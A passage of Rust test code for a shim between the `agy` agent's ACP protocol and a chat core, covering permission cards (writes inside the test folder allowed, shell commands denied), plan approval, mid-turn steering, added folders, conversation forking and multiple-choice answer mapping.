    let model = sent(&out, "session/set_model").map(|line| line["id"].clone());
    let mut out = shim.heard_agent(reply(&mode["id"], json!({})));
    if let Some(model) = model {
        out.extend(shim.heard_agent(reply(&model, json!({}))));
    }
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], "go");
}

/// The real `agy acp`, run by hand (`--ignored`): a new conversation in an empty folder in Asks
/// (ACP's `default`), given one prompt on the model `agy` lists as `gemini-4-hydrogen-low` (a write,
/// allowed if a card asks, and a command, refused if one does), then loaded again by a second
/// process. It prints the shape of every line `agy` sent from its start, never its text, how many permissions it asked for and each card's answer, and the conversation's
/// id, which is cleaned up by hand after (`agy conversations clean <id> --yes` and its
/// `brain/<id>/`). The file must be there afterwards, whatever it holds.
#[test]
#[ignore]
fn a_live_agy_chat_writes_refuses_and_comes_back() {
    let program = crate::process::terminal_program("agy").expect("agy on the PATH");
    // Not in the system's temporary folder: `agy` writes there without asking.
    let folder = tempfile::tempdir_in(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("target")).unwrap();
    let cwd = fs_err(folder.path());

    let minute = Duration::from_secs(90);

    let mut live = Live::start(&program, &cwd, Opening::New, "asks");
    live.core(init());
    let ready = live.until(minute, |frame| frame["type"] == "control_response").expect("the chat came up");
    assert_eq!(ready["response"]["subtype"], "success", "{ready}");
    let session = live.shim.session.clone().unwrap();
    eprintln!("conversation {session}");
    eprintln!("set as {:?} on {:?}", live.shim.current, live.shim.model);

    live.core(message("Create a file named hello.txt in the current folder containing exactly the word hi, then run the shell command `echo pitwall-smoke`. Do nothing else."));
    let end = loop {
        let Some(frame) = live.until(minute * 2, |frame| frame["type"] == "control_request" || frame["type"] == "result") else { panic!("the turn ended") };
        if frame["type"] == "result" {
            break frame;
        }
        let request = &frame["request"];
        // The shim draws a command as `Bash`, its line as `command`.
        let command = request["tool_name"] == "Bash";
        let own = matches!(request["tool_name"].as_str(), Some("Write" | "Edit")) && request["input"]["file_path"].as_str().is_some_and(|path| path.starts_with(&cwd));
        let behavior = if command || !own { "deny" } else { "allow" };
        eprintln!("card {} keys {:?}: {behavior}", request["tool_name"], request["input"].as_object().map(|input| input.keys().cloned().collect::<Vec<_>>()));
        let id = frame["request_id"].as_str().unwrap().to_string();
        live.core(answer(&id, behavior, false));
    };
    eprintln!("turn ended: {} {}", end["subtype"], end["is_error"]);
    eprintln!("permissions asked: {}", live.asked);
    let file = folder.path().join("hello.txt");
    eprintln!("hello.txt there: {}, holds {:?}", file.exists(), std::fs::read_to_string(&file).ok());
    assert!(file.exists(), "agy made hello.txt");
    assert!(live.asked >= 2, "agy asked before the write and before the command");
    let kinds: Vec<String> = live.frames.iter().map(|frame| format!("{}{}", frame["type"].as_str().unwrap_or_default(), frame["subtype"].as_str().map(|sub| format!(":{sub}")).unwrap_or_default())).collect();
    eprintln!("frames: {kinds:?}");
    live.frames.clear();
    drop(live);

    let mut back = Live::start(&program, &cwd, Opening::Load(session.clone()), "asks");
    back.core(init());
    let ready = back.until(minute, |frame| frame["type"] == "control_response").expect("the conversation came back");
    assert_eq!(ready["response"]["subtype"], "success", "{ready}");
    let past = back.frames.iter().find(|frame| frame["kind"] == "history").cloned().unwrap_or(Value::Null);
    let frames = past["frames"].as_array().cloned().unwrap_or_default();
    eprintln!("past: {} frames", frames.len());
    for frame in &frames {
        let content = &frame["message"]["content"];
        eprintln!("  {} {} {}", frame["type"], content[0]["type"], content[0]["name"]);
    }
    eprintln!("set again as {:?}", back.shim.current);
    eprintln!("conversation {session}");
}

use std::io::{BufRead, BufReader, Write};
use std::process::Stdio;
use std::sync::mpsc;
use std::time::{Duration, Instant};

/// A chat's shim on a real `agy acp`.
struct Live {
    child: std::process::Child,
    stdin: std::process::ChildStdin,
    lines: mpsc::Receiver<Value>,
    shim: Shim,
    frames: Vec<Value>,
    /// The permissions `agy` asked for (`session/request_permission`).
    asked: usize,
}
impl Live {
    fn start(program: &std::path::Path, cwd: &str, opening: Opening, mode: &str) -> Self {
        let profile = Profile::antigravity();
        let mut command = command(program, &profile, cwd);
        command.stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::null());
        let mut child = command.spawn().unwrap();
        let stdin = child.stdin.take().unwrap();
        let stdout = child.stdout.take().unwrap();
        let (to, lines) = mpsc::channel();
        std::thread::spawn(move || {
            for line in BufReader::new(stdout).lines().map_while(Result::ok) {
                if let Ok(value) = serde_json::from_str::<Value>(&line) {
                    if to.send(value).is_err() {
                        break;
                    }
                }
            }
        });
        let setup = Setup { profile, opening, cwd: cwd.into(), model: Some("gemini-4-hydrogen-low".into()), mode: mode.into(), history: true, version: "0.0.0".into() };
        Self { child, stdin, lines, shim: Shim::new(setup), frames: Vec::new(), asked: 0 }
    }

    fn take(&mut self, out: Vec<Out>) {
        for line in out {
            match line {
                Out::Agent(line) => {
                    writeln!(self.stdin, "{line}").unwrap();
                    self.stdin.flush().unwrap();
                }
                Out::Core(frame) => self.frames.push(frame),
            }
        }
    }

    fn core(&mut self, frame: Value) {
        let out = self.shim.heard_core(frame);
        self.take(out);
    }

    /// The agent's lines through the shim until `until` holds of a frame it made, or time is up.
    fn until(&mut self, limit: Duration, until: impl Fn(&Value) -> bool) -> Option<Value> {
        let end = Instant::now() + limit;
        loop {
            if let Some(found) = self.frames.iter().find(|frame| until(frame)).cloned() {
                self.frames.retain(|frame| frame != &found);
                return Some(found);
            }
            let left = end.checked_duration_since(Instant::now())?;
            let line = self.lines.recv_timeout(left).ok()?;
            if line["method"] == "session/request_permission" {
                self.asked += 1;
            }
            let update = &line["params"]["update"];
            eprintln!(
                "  agy: {} {} {} {}",
                line["method"].as_str().or(line["id"].as_str().map(|_| "reply")).unwrap_or(if line.get("result").is_some() { "reply" } else { "?" }),
                update["sessionUpdate"].as_str().unwrap_or_default(),
                update["status"].as_str().or(line["params"]["toolCall"]["kind"].as_str()).unwrap_or_default(),
                line["result"]["stopReason"].as_str().unwrap_or_default()
            );
            let out = self.shim.heard_agent(line);
            self.take(out);
        }
    }
}
impl Drop for Live {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

/// By hand, as the one above and as sparing: a question declined, a plan written, approved and made
/// (every turn has to end), a message put into a turn, a copy cut after the first turn and a folder
/// added. The conversations it names are cleaned up by hand after.
#[test]
#[ignore]
fn a_live_agy_chat_asks_plans_steers_and_forks() {
    let program = crate::process::terminal_program("agy").expect("agy on the PATH");
    let (folder, beside) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
    let cwd = fs_err(folder.path());
    let minute = Duration::from_secs(120);
    let is = |kind: &'static str| move |frame: &Value| frame["type"] == kind;
    let card_or_end = |frame: &Value| frame["type"] == "control_request" || frame["type"] == "result";
    let said = |frames: &[Value]| frames.iter().filter(|frame| frame["type"] == "assistant").filter_map(|frame| frame["message"]["content"][0]["text"].as_str().map(str::to_string)).collect::<Vec<_>>().join(" | ");
    let send = |uuid: &str, text: &str, priority: &str| json!({ "type": "user", "uuid": uuid, "priority": priority, "message": { "role": "user", "content": [{ "type": "text", "text": text }] } });

    let mut live = Live::start(&program, &cwd, Opening::New, "plan");
    live.core(init());
    assert_eq!(live.until(minute, is("control_response")).expect("came up")["response"]["subtype"], "success");
    let session = live.shim.session.clone().unwrap();
    eprintln!("conversation {session}");

    live.core(send("m-1", "Remember the word lime. Now ask me with your ask_question tool whether I like tea or coffee. If I give no answer, just say so and stop. Write no plan.", "next"));
    let mut question = false;
    while let Some(frame) = live.until(minute, card_or_end) {
        if frame["type"] == "result" {
            break;
        }
        question |= frame["request"]["tool_name"] == "AskUserQuestion";
        live.core(answer(frame["request_id"].as_str().unwrap(), "deny", false));
    }
    let first = live.frames.iter().rev().find_map(|frame| (frame["type"] == "assistant").then(|| frame["uuid"].as_str().map(str::to_string)).flatten());
    eprintln!("question asked: {question}; said {} bytes; cut at {first:?}", said(&live.frames).len());
    live.frames.clear();

    live.core(send("m-2", "Plan how to create plan.txt in the current folder holding the word fig. Keep the plan to two lines.", "next"));
    let plan = loop {
        let frame = live.until(minute, card_or_end).expect("the planning turn ended");
        eprintln!("planning: {} {}", frame["type"], frame["request"]["tool_name"]);
        if frame["request"]["tool_name"] == "ExitPlanMode" {
            break frame;
        }
    };
    assert!(!folder.path().join("plan.txt").exists(), "nothing is made before the yes");
    live.frames.clear();
    live.core(json!({ "type": "control_response", "response": { "subtype": "success", "request_id": plan["request_id"], "response": { "behavior": "allow", "updatedPermissions": [{ "type": "setMode", "mode": "acceptEdits", "destination": "session" }] } } }));
    let end = loop {
        let frame = live.until(minute, card_or_end).expect("the turn after the yes ended");
        if frame["type"] == "result" {
            break frame;
        }
        eprintln!("card after the yes: {}", frame["request"]["tool_name"]);
        let own = matches!(frame["request"]["tool_name"].as_str(), Some("Write" | "Edit")) && frame["request"]["input"]["file_path"].as_str().is_some_and(|path| path.starts_with(&cwd) || path.contains("/brain/"));
        live.core(answer(frame["request_id"].as_str().unwrap(), if own { "allow" } else { "deny" }, false));
    };
    eprintln!("after the yes: {} in {:?}; plan.txt {}", end["subtype"], live.shim.current, folder.path().join("plan.txt").exists());
    assert!(folder.path().join("plan.txt").exists());
    live.frames.clear();

    live.core(send("m-3", "Count from 1 to 60, one number a line, then stop.", "next"));
    live.until(minute, is("stream_event")).expect("it began");
    live.core(send("m-4", "Also end your answer with the word MANGO.", "next"));
    let mut ends = 0;
    while live.until(if ends == 0 { minute } else { Duration::from_secs(4) }, is("result")).is_some() {
        ends += 1;
    }
    let text = said(&live.frames);
    eprintln!("steered: {ends} end(s), MANGO {}, waiting {}", text.contains("MANGO"), live.shim.later.len());
    assert!(ends >= 1 && live.shim.prompt.is_none() && live.shim.steering.is_none() && text.contains("MANGO"));
    live.frames.clear();

    let added = fs_err(beside.path());
    std::fs::write(beside.path().join("side.txt"), "papaya").unwrap();
    live.core(json!({ "type": "control_request", "request_id": "dir", "request": { "subtype": "register_repo_root", "directory": added } }));
    let answered = live.until(minute, |frame| frame["response"]["request_id"] == "dir").expect("the folder's answer");
    live.core(send("m-5", &format!("Read {added}/side.txt with your file tool and answer with its word alone."), "next"));
    let mut asked = 0;
    while let Some(frame) = live.until(minute, card_or_end) {
        if frame["type"] == "result" {
            break;
        }
        asked += 1;
        let own = frame["request"]["tool_name"] == "Read" && frame["request"]["input"]["file_path"].as_str().is_some_and(|path| path.starts_with(&added));
        live.core(answer(frame["request_id"].as_str().unwrap(), if own { "allow" } else { "deny" }, false));
    }
    eprintln!("folder: {}, cards {asked}, mode {:?}, said the word {}", answered["response"]["subtype"], live.shim.current, said(&live.frames).to_lowercase().contains("papaya"));
    drop(live);

    let at = first.as_deref().and_then(step_of);
    assert!(at.is_some(), "a frame of the first turn names where to cut");
    let mut fork = Live::start(&program, &cwd, Opening::Fork { from: session.clone(), at }, "asks");
    fork.core(init());
    let ready = fork.until(minute, is("control_response")).expect("the copy came up");
    assert_eq!(ready["response"]["subtype"], "success", "{ready}");
    let copy = fork.shim.session.clone().unwrap();
    let past = fork.frames.iter().find(|frame| frame["kind"] == "history").cloned().unwrap_or(Value::Null).to_string();
    eprintln!("conversation {copy} (copy): lime {}, fig {}, MANGO {}, in {:?}", past.contains("lime"), past.contains("fig"), past.contains("MANGO"), fork.shim.current);
    assert!(copy != session && past.contains("lime") && !past.contains("fig") && !past.contains("MANGO"));
}

fn fs_err(path: &std::path::Path) -> String {
    std::fs::canonicalize(path).unwrap().to_string_lossy().into_owned()
}

/// The user's own words beside a multiple choice are never taken for another of its choices.
#[test]
fn own_words_beside_choices_stay_the_users() {
    let schema = json!({ "properties": { "q": { "type": "array", "title": "Which?", "items": { "anyOf": [{ "const": "a", "title": "A" }, { "const": "b", "title": "B" }] } }, "q_other": { "type": "string" } } });
    let fields = fields_of(&schema).unwrap();
    let content = |answer: &str, own: &str| content_of(&fields, &json!({ "Which?": answer }), &json!({ "Which?": { "notes": own } }));
    assert_eq!(content("A, B, later", "B, later"), json!({ "q": ["a"], "q_other": "B, later" }));
    assert_eq!(content("B", "B"), json!({ "q_other": "B" }));
    assert_eq!(content("A, B", ""), json!({ "q": ["a", "b"] }));
}
